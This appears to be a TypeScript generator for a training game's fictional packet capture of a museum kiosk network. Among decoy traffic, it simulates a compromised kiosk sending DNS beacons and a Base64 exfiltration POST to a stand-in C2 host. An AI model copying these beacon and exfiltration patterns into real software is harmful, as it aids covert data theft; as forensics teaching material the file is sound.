/**
 * Mission 1 — capture fictive « kiosk-vlan_2046-03-12_0300.pcapng » (≈ 1 100 trames, 15 minutes).
 * Adresses externes dans les plages réservées à la documentation (RFC 5737) : réalistes, sans propriétaire.
 *
 * Trame de fond : bornes en TLS vers les collections, DNS, NTP, ARP, SSDP, mDNS, DHCP, ICMP,
 *                 formulaires d'avis des visiteurs, intranet du personnel.
 * Leurres Base64 : authentification Basic de l'imprimante, cookies de session JWT.
 * Malveillant   : kiosk-07 (192.168.1.66) émet une balise DNS toutes les 60 s vers cdn-update.mnem0s.net,
 *                 récupère une tâche, puis exfiltre UN message Base64 dans un POST /api/v2/telemetry.
 */
import { toBase64 } from '../core/encoding'
import { rng } from '../core/rng'
import { buildPacket, type AppSpec, type FrameSpec, type Packet } from '../wireshark/packet'

export const CAPTURE_NAME = 'kiosk-vlan_2046-03-12_0300.pcapng'
/** Début de capture : 2046-03-12 03:00:00 heure locale (02:00:00 UTC) */
export const CAPTURE_EPOCH = Date.UTC(2046, 2, 12, 2, 0, 0) / 1000
export const C2_DOMAIN = 'cdn-update.mnem0s.net'
export const C2_IP = '203.0.113.66'
export const EXFIL_PLAINTEXT = 'MNEMOS::EXFIL::SRC=192.168.1.66::KEY=ARCHIVE_66::TARGET=ARCHIVES/PASSE'

interface Host {
  name: string
  ip: string
  mac: string
}

const GW: Host = { name: 'gw', ip: '192.168.1.1', mac: '00:1b:54:aa:01:01' }
const KIOSK_IPS = [61, 62, 63, 64, 65, 66, 67, 68, 69, 70, 71, 72]
const KIOSKS: Host[] = KIOSK_IPS.map((n, i) => {
  const ip = `192.168.1.${n}`
  const name = n === 66 ? 'kiosk-07' : `kiosk-${String(i < 6 ? i + 1 : i + 2).padStart(2, '0')}`
  return { name, ip, mac: n === 66 ? 'b8:27:eb:20:46:66' : `b8:27:eb:${(0x10 + i).toString(16)}:${(0x30 + n).toString(16)}:${(0x50 + i * 3).toString(16)}` }
})
const KIOSK07 = KIOSKS.find((k) => k.ip === '192.168.1.66')!
const STAFF: Host[] = [21, 22, 23, 24].map((n) => ({ name: `staff-${n}`, ip: `192.168.1.${n}`, mac: `f8:bc:12:4a:${n.toString(16).padStart(2, '0')}:9e` }))
const PRINTER: Host = { name: 'printer', ip: '192.168.1.30', mac: '3c:d9:2b:61:0f:30' }
const COLLECTIONS = '10.0.8.20'
const NTP = '10.0.0.123'
const UPDATE_CDN = '198.51.100.10'

const isLocal = (ip: string) => ip.startsWith('192.168.1.')

/** Clé d'un flux TCP : sert à numéroter les flux comme Wireshark (ordre d'apparition). */
type Spec = FrameSpec & { convId?: number }

export function generateCapture(seed = 2046): Packet[] {
  const r = rng(seed)
  const specs: Spec[] = []
  let conv = 0
  let dnsId = 0x1a2b

  const macFor = (ip: string, hosts: Host[]) => (isLocal(ip) ? hosts.find((h) => h.ip === ip)?.mac ?? GW.mac : GW.mac)
  const ALL: Host[] = [GW, ...KIOSKS, ...STAFF, PRINTER]

  /** Conversation TCP complète : poignée de main, échanges (chacun acquitté), fermeture. */
  function tcp(client: Host, server: { ip: string; port: number }, t0: number, msgs: { from: 'c' | 's'; app: AppSpec; len: number }[], rtt = 0.0012) {
    const id = conv++
    const cport = r.int(49152, 60999)
    const srvMac = macFor(server.ip, ALL)
    const cliToSrv = { srcMac: client.mac, dstMac: srvMac }
    const srvToCli = { srcMac: srvMac, dstMac: client.mac }
    const ttlS = isLocal(server.ip) ? 64 : server.ip.startsWith('10.') ? 63 : 52
    const isn = r.int(1, 2 ** 31)
    let cs = 0
    let ss = 0
    let t = t0
    const push = (dir: 'c' | 's', flags: NonNullable<FrameSpec['tcp']>['flags'], app?: AppSpec, len = 0) => {
      const fromC = dir === 'c'
      specs.push({
        time: t,
        ...(fromC ? cliToSrv : srvToCli),
        ip: fromC ? { src: client.ip, dst: server.ip, ttl: 64 } : { src: server.ip, dst: client.ip, ttl: ttlS },
        tcp: { sport: fromC ? cport : server.port, dport: fromC ? server.port : cport, seq: fromC ? cs : ss, ack: fromC ? ss : cs, flags, win: fromC ? 64240 : 65160 },
        app,
        convId: id,
        fromClient: fromC,
        isn,
      })
      if (fromC) cs += len + (flags.syn || flags.fin ? 1 : 0)
      else ss += len + (flags.syn || flags.fin ? 1 : 0)
    }
    push('c', { syn: true })
    t += rtt
    push('s', { syn: true, ack: true })
    t += rtt * 0.2
    push('c', { ack: true })
    for (const m of msgs) {
      t += 0.0004 + r.next() * 0.003
      push(m.from, { psh: true, ack: true }, m.app, m.len)
      t += rtt
      push(m.from === 'c' ? 's' : 'c', { ack: true })
    }
    t += 0.01 + r.next() * 0.2
    push('c', { fin: true, ack: true })
    t += rtt
    push('s', { fin: true, ack: true })
    t += rtt * 0.2
    push('c', { ack: true })
  }

  const httpMsg = (from: 'c' | 's', text: string) => ({ from, app: { kind: 'http' as const, text }, len: new TextEncoder().encode(text).length })
  const tlsMsg = (from: 'c' | 's', type: 'client_hello' | 'server_hello' | 'app', sni?: string) => {
    const length = type === 'app' ? r.int(90, 1300) : 0
    const app: AppSpec = { kind: 'tls', type, sni, length, seed: r.int(1, 1e9) }
    const len = type === 'app' ? length + 5 : type === 'client_hello' ? 60 + (sni?.length ?? 0) : 56
    return { from, app, len }
  }

  function dns(client: Host, t: number, qname: string, answers: string[], qtype: 'A' | 'TXT' = 'A', rcode = 0) {
    const id = dnsId++ & 0xffff
    const sport = r.int(30000, 65000)
    specs.push({ time: t, srcMac: client.mac, dstMac: GW.mac, ip: { src: client.ip, dst: GW.ip }, udp: { sport, dport: 53 }, app: { kind: 'dns', id, response: false, qname, qtype } })
    specs.push({ time: t + 0.0009 + r.next() * 0.02, srcMac: GW.mac, dstMac: client.mac, ip: { src: GW.ip, dst: client.ip }, udp: { sport: 53, dport: sport }, app: { kind: 'dns', id, response: true, qname, qtype, answers, rcode } })
  }

  const jwt = (sub: string, role: string) =>
    `${toBase64('{"alg":"HS256","typ":"JWT"}').replace(/=+$/, '')}.${toBase64(JSON.stringify({ sub, role, iat: 2404432800 })).replace(/=+$/, '')}.${toBase64(`sig-${sub}-${role}`).replace(/=+$/, '')}`

  // ——— Trafic de fond ———
  for (const k of KIOSKS) {
    // Consultation des collections (TLS), avec résolution DNS de temps en temps
    for (let s = 0; s < 4; s++) {
      const t0 = r.int(5, 880) + r.next()
      if (r.chance(0.35)) dns(k, t0 - 0.05, 'collections.humanity2046.museum', [COLLECTIONS])
      const sni = 'collections.humanity2046.museum'
      tcp(k, { ip: COLLECTIONS, port: 443 }, t0, [tlsMsg('c', 'client_hello', sni), tlsMsg('s', 'server_hello'), tlsMsg('c', 'app'), tlsMsg('s', 'app')])
    }
    // Vérification de mises à jour légitime
    if (r.chance(0.5)) {
      const t0 = r.int(30, 870)
      dns(k, t0 - 0.04, 'update.humanity2046.museum', [UPDATE_CDN])
      tcp(k, { ip: UPDATE_CDN, port: 443 }, t0, [tlsMsg('c', 'client_hello', 'update.humanity2046.museum'), tlsMsg('s', 'server_hello'), tlsMsg('c', 'app'), tlsMsg('s', 'app')], 0.028)
    }
    // NTP
    const tn = r.int(10, 880)
    specs.push({ time: tn, srcMac: k.mac, dstMac: GW.mac, ip: { src: k.ip, dst: NTP }, udp: { sport: 123, dport: 123 }, app: { kind: 'ntp', mode: 3 } })
    specs.push({ time: tn + 0.0021, srcMac: GW.mac, dstMac: k.mac, ip: { src: NTP, dst: k.ip, ttl: 63 }, udp: { sport: 123, dport: 123 }, app: { kind: 'ntp', mode: 4 } })
  }

  // Avis des visiteurs : POST légitimes (leurres pour « http.request.method == POST »)
  const comments = ['Superbe+exposition', 'Tr%C3%A8s+instructif', 'Les+enfants+ont+ador%C3%A9', 'Salle+%C3%A9nergie+passionnante', 'Un+peu+trop+de+monde', 'Merci+MNEMOS+pour+la+visite']
  for (let i = 0; i < 10; i++) {
    const k = r.pick(KIOSKS.filter((x) => x !== KIOSK07))
    const body = `rating=${r.int(3, 5)}&comment=${r.pick(comments)}&lang=fr&kiosk=${k.name}`
    const token = jwt(k.name, 'kiosk')
    tcp(k, { ip: COLLECTIONS, port: 80 }, r.int(20, 880) + r.next(), [
      httpMsg('c', `POST /feedback HTTP/1.1\r\nHost: collections.humanity2046.museum\r\nUser-Agent: HumanityKiosk/4.6 (Linux; armv8)\r\nCookie: session=${token}\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: ${body.length}\r\n\r\n${body}`),
      httpMsg('s', 'HTTP/1.1 204 No Content\r\nServer: nginx\r\n\r\n'),
    ])
  }

  // Intranet du personnel (cookies JWT)
  for (let i = 0; i < 6; i++) {
    const st = r.pick(STAFF)
    const page = r.pick(['/intranet/planning', '/intranet/expositions', '/intranet/incidents', '/intranet/annuaire'])
    const html = `<html><head><title>Intranet HUMANITY 2046</title></head><body><h1>${page.split('/')[2]}</h1></body></html>`
    tcp(st, { ip: COLLECTIONS, port: 80 }, r.int(20, 880) + r.next(), [
      httpMsg('c', `GET ${page} HTTP/1.1\r\nHost: intranet.humanity2046.museum\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) Edge/131.0\r\nCookie: session=${jwt(st.name, 'staff')}\r\n\r\n`),
      httpMsg('s', `HTTP/1.1 200 OK\r\nServer: nginx\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: ${html.length}\r\n\r\n${html}`),
    ])
  }

  // Supervision de l'imprimante : Basic auth (leurre Base64 classique)
  for (let i = 0; i < 7; i++) {
    const json = `{"status":"ready","toner":${r.int(20, 90)},"jobs":${r.int(0, 3)}}`
    tcp(STAFF[0], { ip: PRINTER.ip, port: 80 }, 60 + i * 120 + r.next(), [
      httpMsg('c', `GET /hp/device/status.json HTTP/1.1\r\nHost: 192.168.1.30\r\nAuthorization: Basic ${toBase64('printer:museum2046')}\r\nUser-Agent: PrinterMonitor/2.1\r\n\r\n`),
      httpMsg('s', `HTTP/1.1 200 OK\r\nServer: HP-ChaiSOE/1.0\r\nContent-Type: application/json\r\nContent-Length: ${json.length}\r\n\r\n${json}`),
    ])
  }

  // ARP, SSDP, mDNS, ICMP, DHCP
  for (let i = 0; i < 20; i++) {
    const h = r.pick([...KIOSKS, ...STAFF, PRINTER])
    const t = r.int(1, 895) + r.next()
    specs.push({ time: t, srcMac: h.mac, dstMac: 'ff:ff:ff:ff:ff:ff', arp: { op: 1, senderMac: h.mac, senderIp: h.ip, targetMac: '00:00:00:00:00:00', targetIp: GW.ip } })
    specs.push({ time: t + 0.0003, srcMac: GW.mac, dstMac: h.mac, arp: { op: 2, senderMac: GW.mac, senderIp: GW.ip, targetMac: h.mac, targetIp: h.ip } })
  }
  for (let i = 0; i < 12; i++) {
    const k = r.pick(KIOSKS)
    specs.push({
      time: r.int(1, 895) + r.next(),
      srcMac: k.mac,
      dstMac: '01:00:5e:7f:ff:fa',
      ip: { src: k.ip, dst: '239.255.255.250', ttl: 4 },
      udp: { sport: 1900, dport: 1900 },
      app: { kind: 'ssdp', text: `NOTIFY * HTTP/1.1\r\nHOST: 239.255.255.250:1900\r\nNT: urn:humanity2046:device:kiosk:1\r\nNTS: ssdp:alive\r\nUSN: uuid:${k.name}\r\n\r\n` },
    })
  }
  for (let i = 0; i < 10; i++) {
    const h = r.pick([PRINTER, ...STAFF])
    specs.push({ time: r.int(1, 895) + r.next(), srcMac: h.mac, dstMac: '01:00:5e:00:00:fb', ip: { src: h.ip, dst: '224.0.0.251', ttl: 255 }, udp: { sport: 5353, dport: 5353 }, app: { kind: 'dns', id: 0, response: true, qname: h === PRINTER ? '_ipp._tcp.local' : `${h.name}._smb._tcp.local`, qtype: 'TXT', answers: ['txtvers=1'], mdns: true } })
  }
  for (let i = 0; i < 4; i++) {
    const st = STAFF[1]
    const t = 200 + i * 1.01
    specs.push({ time: t, srcMac: st.mac, dstMac: PRINTER.mac, ip: { src: st.ip, dst: PRINTER.ip }, icmp: { type: 8, id: 0x0001, seq: 100 + i } })
    specs.push({ time: t + 0.0008, srcMac: PRINTER.mac, dstMac: st.mac, ip: { src: PRINTER.ip, dst: st.ip }, icmp: { type: 0, id: 0x0001, seq: 100 + i } })
  }
  const xid = 0x3903f326
  const newKiosk = KIOSKS[11]
  ;(['Discover', 'Request', 'ACK'] as const).forEach((msg, i) =>
    specs.push({
      time: 420 + i * 0.004,
      srcMac: msg === 'ACK' ? GW.mac : newKiosk.mac,
      dstMac: msg === 'ACK' ? newKiosk.mac : 'ff:ff:ff:ff:ff:ff',
      ip: msg === 'ACK' ? { src: GW.ip, dst: newKiosk.ip } : { src: '0.0.0.0', dst: '255.255.255.255' },
      udp: msg === 'ACK' ? { sport: 67, dport: 68 } : { sport: 68, dport: 67 },
      app: { kind: 'dhcp', msg, xid, clientMac: newKiosk.mac, yiaddr: msg === 'ACK' ? newKiosk.ip : '0.0.0.0' },
    }),
  )

  // ——— Activité malveillante de kiosk-07 ———
  const label = () => Array.from({ length: 12 }, () => r.pick([...'abcdefghijklmnopqrstuvwxyz234567'])).join('')
  for (let i = 0; i < 15; i++) dns(KIOSK07, 37.4 + i * 60 + r.next() * 0.4, `${label()}.${C2_DOMAIN}`, [C2_IP])
  const taskJson = '{"task":"exfil","target":"archives","interval":60,"stage":3}'
  tcp(
    KIOSK07,
    { ip: C2_IP, port: 80 },
    540.21,
    [
      httpMsg('c', `GET /api/v2/tasks?id=kiosk-07 HTTP/1.1\r\nHost: ${C2_DOMAIN}\r\nUser-Agent: KioskUpdater/1.0\r\nAccept: */*\r\n\r\n`),
      httpMsg('s', `HTTP/1.1 200 OK\r\nServer: nginx\r\nContent-Type: application/json\r\nContent-Length: ${taskJson.length}\r\n\r\n${taskJson}`),
    ],
    0.031,
  )
  const blob = toBase64(EXFIL_PLAINTEXT)
  const body = `id=kiosk-07&seq=31&blob=${blob}`
  const ack = '{"ack":true,"next":"wipe"}'
  tcp(
    KIOSK07,
    { ip: C2_IP, port: 80 },
    612.48,
    [
      httpMsg('c', `POST /api/v2/telemetry HTTP/1.1\r\nHost: ${C2_DOMAIN}\r\nUser-Agent: KioskUpdater/1.0\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: ${body.length}\r\n\r\n${body}`),
      httpMsg('s', `HTTP/1.1 200 OK\r\nServer: nginx\r\nContent-Type: application/json\r\nContent-Length: ${ack.length}\r\n\r\n${ack}`),
    ],
    0.031,
  )

  // ——— Tri chronologique, numéros de flux dans l'ordre d'apparition, dissection ———
  specs.sort((a, b) => a.time - b.time)
  const streamOf = new Map<number, number>()
  for (const s of specs) {
    if (s.convId !== undefined && !streamOf.has(s.convId)) streamOf.set(s.convId, streamOf.size)
    if (s.convId !== undefined) s.stream = streamOf.get(s.convId)
  }
  return specs.map((s, i) => buildPacket(s, i + 1))
}
